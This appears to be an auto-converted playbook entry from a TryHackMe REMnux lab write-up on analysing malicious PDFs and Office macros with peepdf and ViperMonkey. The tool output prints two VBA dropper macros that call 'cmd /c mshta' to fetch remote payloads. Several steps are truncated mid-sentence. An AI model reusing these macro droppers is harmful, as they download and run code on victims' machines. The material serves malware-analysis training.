---
id: challenge-mal-remnux-the-redux-535fca
name: MAL REMnux The Redux
description: Welcome to the redux of REMnux. Since the release of the previous REMnux room, REMnux has had substantial changes, rendering the previous room outdated and impossible to complete. I have taken the opportunity to recreate the room covering REMnux from scratch, taking a very different approach to ensure you get to use all the facilities that make REMnux unique. How Have I Designed This Room Differently? I've now re-designed the content for this room to get you as hands-on with REMnux and its tools as possible...gone are the days of reading cheatsheets for tasks; it's time for you to get stuck in
category: forensics
triggers: [mal remnux the redux, memory_forensics, unknown, mal, remnux, redux]
tools: [python, strings, file, volatility, autopsy]
artifacts: [.pdf]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-39b9dc357614
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# MAL REMnux The Redux

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-39b9dc357614.json` (`TECH-398B638176D481BD`)
**Source validation:** `imported`

## When to use

- MAL REMnux The Redux
- memory_forensics
- Unknown

## Steps

### 1. 3. Analysing Malicious PDF's

﻿A Blast From the Past We're back at this old chestnut, analysing malicious PDF files. In the previous room, you were analysing a PDF file for potential javascript code. PDF's are capable of containing many more types of code that can be executed without the user's knowledge. This includes: Javascript Python Executables Powershell Shellcode Not only will this task be covering Javascript embeds (like we did previously), but also analysing embedded executables. Looking for Embedded Javascript We p Documented artifact: remnux@thm-remnux:~/Tasks/3$ peepdf notsuspicious.pdf Warning: PyV8 is not installed!! File: notsuspicious.pdf MD5: 2992490eb3c13d8006e8e17315a9190e SHA1: 75884015d6d984a4fcde046159f4c8f9857500ee SHA256: 83fefd2512591b8d06cda47d56650f9cbb75f2e8dbe0ab4186bf4c0483ef468a Size: 28891 bytes Version: 1.7 Binary: True Linearized: False Encrypted: False Updates: 0 Objects: 18 Streams: 3 URIs: 0 Comments: 0 Errors: 0 Version 0: Catalog: 1 Info: 7 Objects (18): [1, 2, 3, 4, 5, 6, 7, 

**Expected:** output confirming that there's Javascript present, but also how it is executed? OpenAction will execute the code when the PDF is launched.

### 2. 4. Analysing Malicious Microsoft Office Macros

The Change in Focus from APT's Malware infection via malicious macros (or scripts within Microsoft Office products such as Word and Excel) are some of the most successful attacks to date. For example, current APT campaigns such as Emotet, QuickBot infect users by sending seemingly legitimate documents attached to emails i.e. an invoice for business. However, once opened, execute malicious code without the user knowing. This malicious code is often used in what's known as a "dropper attack", wher

```bash
remnux@thm-remnux:~/Tasks$ cd 4
remnux@thm-remnux:~/Tasks/4$ ls
DefinitelyALegitInvoice.doc  Taxes2020.doc
remnux@thm-remnux:~/Tasks/4$ vmonkey DefinitelyALegitInvoice.doc 
 _    ___                 __  ___            __             
| |  / (_)___  ___  _____/  |/  /___  ____  / /_____  __  __
| | / / / __ \/ _ \/ ___/ /|_/ / __ \/ __ \/ //_/ _ \/ / / /
| |/ / / /_/ /  __/ /  / /  / / /_/ / / / / ,
    from unotools import Socket, connect
ModuleNotFoundError: No module named 'unotools'
ERROR    Running export_all_excel_sheets.py failed. Command '['python3', '/opt/vipermonkey/src/vipermonkey/vipermonkey/export_all_excel_sheets.py', '/tmp/tmp_excel_file_4517180779']' returned non-zero exit status 1        
ERROR    Reading in file as Excel with xlrd failed. Can't find workbook in OLE2 compound document                                                   
INFO     Saving dropped analysis artifacts in .//DefinitelyALegitInvoice.doc_artifacts/                                                             
INFO     Parsing VB...
-------------------------------------------------------------------------------
VBA MACRO ThisDocument.cls 
in file:  - OLE stream: u'Macros/VBA/ThisDocument'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
-------------------------------------------------------------------------------
VBA CODE (with long lines collapsed):
Private Sub DefoLegit()
    Shell ("cmd /c mshta http://{target_ip}:4444/MyDropper.exe")
End Sub
-------------------------------------------------------------------------------
PARSING VBA CODE:
INFO     parsed Sub DefoLegit (): 1 statement(s)
INFO     Reading document variables...
INFO     Reading document comments...
INFO     Reading Shapes object text fields...
INFO     Reading InlineShapes object text fields...
INFO     Reading TextBox and RichEdit object text fields...
INFO     Reading custom document properties...
INFO     Reading embedded object text fields...
INFO     Reading document text and tables...
Traceback (most recent call last):
  File "/opt/vipermonkey/src/vipermonkey/vipermonkey/export_doc_text.py", line 17, in 
    from unotools import Socket, connect
ModuleNotFoundError: No module named 'unotools'
ERROR    Running export_doc_text.py failed. Command '['python3', '/opt/vipermonkey/src/vipermonkey/vipermonkey/export_doc_text.py', '--text', '-f', '/tmp/tmp_word_file_5917811720']' returned non-zero exit status 1         
INFO     Reading form variables...

-------------------------------------------------------------------------------
TRACING VBA CODE (entrypoint = Auto*):
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/xap/1.0/sType/ResourceEvent'                                                   
INFO     Found possible intermediate IOC (URL): 'http://www.w3.org/1999/02/22-rdf-syntax-ns'                                                        
INFO     Found possible intermediate IOC (URL): 'http://purl.org/dc/elements/1.1/'                                                                  
INFO     Found possible intermediate IOC (URL): 'http://schemas.openxmlformats.org/drawingml/2006/main'                                             
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/xap/1.0/mm/'                                                                   
INFO     Found possible intermediate IOC (URL): 'http://{target_ip}:4444/MyDropper.exe'                                                               
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/photoshop/1.0/'                                                                
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/xap/1.0/'                                                                      
INFO     Emulating loose statements...
WARNING  No entry points found. Using heuristics to find entry points...
INFO     ACTION: Found Heuristic Entry Point - params 'DefoLegit' - 
INFO     evaluating Sub DefoLegit
INFO     Calling Procedure: Shell("['cmd /c mshta http://{target_ip}:4444/MyDropper.exe']")                                                           
INFO     Shell('cmd /c mshta http://{target_ip}:4444/MyDropper.exe')
INFO     ACTION: Execute Command - params 'cmd /c mshta http://{target_ip}:4444/MyDropper.e
```

**Expected:** show a pop-up for demonstration purposes.

### 3. 4. Analysing Malicious Microsoft Office Macros (command 2)

The Change in Focus from APT's Malware infection via malicious macros (or scripts within Microsoft Office products such as Word and Excel) are some of the most successful attacks to date. For example, current APT campaigns such as Emotet, QuickBot infect users by sending seemingly legitimate documents attached to emails i.e. an invoice for business. However, once opened, execute malicious code without the user knowing. This malicious code is often used in what's known as a "dropper attack", wher

```bash
remnux@thm-remnux:~/Tasks/4$ vmonkey Taxes2020.doc 
 _    ___                 __  ___            __             
| |  / (_)___  ___  _____/  |/  /___  ____  / /_____  __  __
| | / / / __ \/ _ \/ ___/ /|_/ / __ \/ __ \/ //_/ _ \/ / / /
| |/ / / /_/ /  __/ /  / /  / / /_/ / / / / ,
    from unotools import Socket, connect
ModuleNotFoundError: No module named 'unotools'
ERROR    Running export_all_excel_sheets.py failed. Command '['python3', '/opt/vipermonkey/src/vipermonkey/vipermonkey/export_all_excel_sheets.py', '/tmp/tmp_excel_file_6874051711']' returned non-zero exit status 1        
ERROR    Reading in file as Excel with xlrd failed. Can't find workbook in OLE2 compound document                                                   
INFO     Saving dropped analysis artifacts in .//Taxes2020.doc_artifacts/
INFO     Parsing VB...
-------------------------------------------------------------------------------
VBA MACRO ThisDocument.cls 
in file:  - OLE stream: u'Macros/VBA/ThisDocument'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
-------------------------------------------------------------------------------
VBA CODE (with long lines collapsed):
Private Sub X544FE()
    Shell ("cmd /c mshta http://tryhackme.com/notac2cserver.sh")
End Sub
-------------------------------------------------------------------------------
PARSING VBA CODE:
INFO     parsed Sub X544FE (): 1 statement(s)
INFO     Reading document variables...
INFO     Reading document comments...
INFO     Reading Shapes object text fields...
INFO     Reading InlineShapes object text fields...
INFO     Reading TextBox and RichEdit object text fields...
INFO     Reading custom document properties...
INFO     Reading embedded object text fields...
INFO     Reading document text and tables...
Traceback (most recent call last):
  File "/opt/vipermonkey/src/vipermonkey/vipermonkey/export_doc_text.py", line 17, in 
    from unotools import Socket, connect
ModuleNotFoundError: No module named 'unotools'
ERROR    Running export_doc_text.py failed. Command '['python3', '/opt/vipermonkey/src/vipermonkey/vipermonkey/export_doc_text.py', '--text', '-f', '/tmp/tmp_word_file_6155421071']' returned non-zero exit status 1         
INFO     Reading form variables...

-------------------------------------------------------------------------------
TRACING VBA CODE (entrypoint = Auto*):
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/xap/1.0/sType/ResourceEvent'                                                   
INFO     Found possible intermediate IOC (URL): 'http://www.w3.org/1999/02/22-rdf-syntax-ns'                                                        
INFO     Found possible intermediate IOC (URL): 'http://purl.org/dc/elements/1.1/'                                                                  
INFO     Found possible intermediate IOC (URL): 'http://schemas.openxmlformats.org/drawingml/2006/main'                                             
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/xap/1.0/mm/'                                                                   
INFO     Found possible intermediate IOC (URL): 'http://tryhackme.com/notac2cserver.sh'                                                             
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/photoshop/1.0/'                                                                
INFO     Found possible intermediate IOC (URL): 'http://ns.adobe.com/xap/1.0/'                                                                      
INFO     Emulating loose statements...
WARNING  No entry points found. Using heuristics to find entry points...
INFO     ACTION: Found Heuristic Entry Point - params 'X544FE' - 
INFO     evaluating Sub X544FE
INFO     Calling Procedure: Shell("['cmd /c mshta http://tryhackme.com/notac2cserver.sh']")                                                         
INFO     Shell('cmd /c mshta http://tryhackme.com/notac2cserver.sh')
INFO     ACTION: Execute Command - params 'cmd /c mshta http://tryhackme.com/notac2cserver.sh' - Shell function                                     
INFO     ACTION: Found Heuristic Entry Point - params 'X544FE' - 
INFO     evaluating Sub X544FE
INFO     Calling Procedure: Shell("['cmd /c mshta http://tryh
```

**Expected:** show a pop-up for demonstration purposes.

## Placeholders to review

`ERROR`, `OLE2`, `INFO`, `VBA`, `MACRO`, `OLE`, `CODE`, `PARSING`, `TRACING`, `IOC`, `WARNING`, `ACTION`, `X544FE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
